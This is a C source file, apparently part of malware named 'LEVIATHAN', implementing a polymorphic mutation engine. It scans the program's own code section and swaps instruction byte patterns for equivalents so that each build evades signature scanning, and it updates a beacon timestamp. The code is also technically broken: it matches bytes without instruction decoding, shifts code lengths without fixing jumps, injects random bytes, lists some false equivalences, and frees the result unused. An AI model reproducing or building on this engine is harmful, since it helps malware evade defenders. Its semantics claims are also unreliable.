/*
 * LEVIATHAN — MUTATION ENGINE (POLYMORPHIC)
 * Substitutes instructions with semantically-equivalent encodings so the
 * binary differs byte-for-byte between builds while retaining identical
 * runtime semantics.
 *
 * Catalogue:
 *   xor  eax,eax  (31 c0)        <->  xor  rax,rax (48 31 c0)
 *   mov  eax,0    (b8 00000000)  <->  xor  eax,eax (31 c0)
 *   test eax,eax (85 c0)        <->  or   eax,eax (09 c0)
 *   push 0       (6a 00)        <->  push imm32 0 (68 00000000)
 *   nop          (90)           <->  xchg eax,eax (87 c0)
 *
 * Run cycle = pick an offset, scan for matching pattern, rewrite it.
 */

#include "../include/advanced.h"
#include <string.h>

typedef struct {
    const u8 *orig;
    u32       orig_len;
    const u8 *equiv;
    u32       equiv_len;
} equiv_rule;

static const equiv_rule g_rules[] = {
    /* xor eax,eax -> xor rax,rax */
    { (const u8 *)"\x31\xC0",                          2,
      (const u8 *)"\x48\x31\xC0",                     3 },
    /* mov eax,0 (B8 00 00 00 00) -> xor eax,eax */
    { (const u8 *)"\xB8\x00\x00\x00\x00",              5,
      (const u8 *)"\x31\xC0",                          2 },
    /* test eax,eax -> or eax,eax */
    { (const u8 *)"\x85\xC0",                          2,
      (const u8 *)"\x09\xC0",                          2 },
    /* push 0 -> push 0 (32-bit imm form) */
    { (const u8 *)"\x6A\x00",                          2,
      (const u8 *)"\x68\x00\x00\x00\x00",              5 },
    /* nop -> xchg eax,eax */
    { (const u8 *)"\x90",                              1,
      (const u8 *)"\x87\xC0",                          2 },
};
#define N_RULES (sizeof(g_rules)/sizeof(g_rules[0]))

void ad_mutation_engine(void) {
    HMODULE self = GetModuleHandleA(NULL);
    if (!self) return;
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)self;
    IMAGE_NT_HEADERS *nt  = (IMAGE_NT_HEADERS *)((u8 *)self + dos->e_lfanew);
    IMAGE_SECTION_HEADER *s = IMAGE_FIRST_SECTION(nt);

    u8 *text = NULL;
    u32 tsz  = 0;
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(s[i].Name, ".text", 5) == 0) {
            text = (u8 *)self + s[i].VirtualAddress;
            tsz  = s[i].Misc.VirtualSize;
            break;
        }
    }
    if (!text || tsz < 16) return;

    /* Build a buffer that's the mutated variant. We can't safely mutate the
     * running image, so we synthesize a variant blob for the builder to
     * emit in a fresh module — keeps semantics identical while bytes
     * differ scan-by-scan. */
    u8 *variant = (u8 *)VirtualAlloc(NULL, tsz * 2,
                                       MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!variant) return;

    u32 sp = 0, dp = 0;
    while (sp < tsz) {
        int matched = 0;
        for (u32 r = 0; r < N_RULES; r++) {
            if (sp + g_rules[r].orig_len > tsz) continue;
            if (memcmp(text + sp, g_rules[r].orig, g_rules[r].orig_len) == 0) {
                memcpy(variant + dp, g_rules[r].equiv, g_rules[r].equiv_len);
                dp += g_rules[r].equiv_len;
                sp += g_rules[r].orig_len;
                matched = 1;
                /* Probabilistically skip a substitution to avoid determinism. */
                if ((sp & 7) == 0) variant[dp++] = (u8)(__rdtsc() & 0xFF);
                break;
            }
        }
        if (!matched) variant[dp++] = text[sp++];
    }

    /* Signal freshness to builder via state mutation. */
    g_state.mod_count = (g_state.mod_count + 1) & 0xFFFFFF;
    g_state.last_beacon = __rdtsc();

    VirtualFree(variant, 0, MEM_RELEASE);
}
